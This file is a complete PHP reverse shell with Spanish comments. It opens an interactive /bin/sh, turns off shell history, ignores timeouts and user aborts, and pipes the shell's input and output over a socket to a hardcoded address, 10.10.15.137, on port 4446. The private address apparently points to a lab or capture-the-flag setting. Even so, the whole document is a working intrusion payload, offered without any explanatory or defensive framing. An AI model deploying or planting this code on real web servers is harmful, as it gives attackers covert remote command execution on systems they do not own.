<?php
// Evita que PHP mate el script por tiempo de ejecución
set_time_limit(0);
ignore_user_abort(true);

$ip = '10.10.15.137'; 
$port = 4446;

$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'unset HISTFILE; /bin/sh -i';

$daemon = proc_open($shell, array(
    0 => array("pipe", "r"), // stdin
    1 => array("pipe", "w"), // stdout
    2 => array("pipe", "w")  // stderr
), $pipes);

if (!is_resource($daemon)) {
    exit(1);
}

$fp = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$fp) {
    exit(1);
}

// Hacemos que los pipes no sean bloqueantes
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($fp, 0);

while (!feof($fp)) {
    $read_a = array($fp, $pipes[1], $pipes[2]);
    $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

    if (in_array($fp, $read_a)) {
        $input = fread($fp, $chunk_size);
        fwrite($pipes[0], $input);
    }

    if (in_array($pipes[1], $read_a)) {
        $input = fread($pipes[1], $chunk_size);
        fwrite($fp, $input);
    }

    if (in_array($pipes[2], $read_a)) {
        $input = fread($pipes[2], $chunk_size);
        fwrite($fp, $input);
    }
}

fclose($fp);
foreach($pipes as $pipe) fclose($pipe);
proc_close($daemon);
?>
